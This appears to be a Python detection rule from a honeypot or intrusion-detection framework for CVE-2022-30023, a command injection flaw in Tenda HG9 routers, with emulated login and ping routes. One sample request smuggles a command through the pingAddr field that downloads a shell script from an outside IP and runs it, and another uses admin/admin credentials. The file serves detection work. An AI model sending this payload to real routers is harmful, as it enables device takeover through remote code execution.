from detection.rules.rule import Rule, Route, Extract, Resp, Sample, LOGIN

LOGIN_RESPONSE = b'<html>BroadBand Device Webserver</html>'
CMD_RESPONSE = b'<html>BroadBand Device Webserver<body><pre>command not found<form>'\
               b'<input type=button value=null></body></html>'


class Cve_2022_30023(Rule):

    cve = "CVE-2022-30023"
    description = "Tenda HG9 router remote command execution"
    tags = ('iot', 'rce')
    routes = (
        Route('POST', path='/boaform/admin/formLogin', verdict=LOGIN,
              user=Extract('form', 'username'),
              password=(Extract('form', 'psd'), Extract('form', 'password')),
              response=Resp(body=LOGIN_RESPONSE)),
        Route('POST', path='/boaform/formPing',
              extract=Extract('form', 'pingAddr', regex=r'^;?(.*)'),
              response=Resp(body=CMD_RESPONSE)),
    )
    keywords = ('BroadBand Device Webserver', 'Tenda HG9')
    samples = (
        Sample('POST', '/boaform/admin/formLogin', body='username=admin&psd=admin', expect=LOGIN),
        Sample('POST', '/boaform/formPing',
               body='target_addr=&waninf=1_INTERNET_R_VID_&pingAddr=%3Bcd%20%2Ftmp%3Bwget%20http%3A%2F%2F'
                    '203.0.113.5%2Ft.sh%3Bsh%20t.sh',
               command='cd /tmp;wget http://203.0.113.5/t.sh;sh t.sh'),
    )
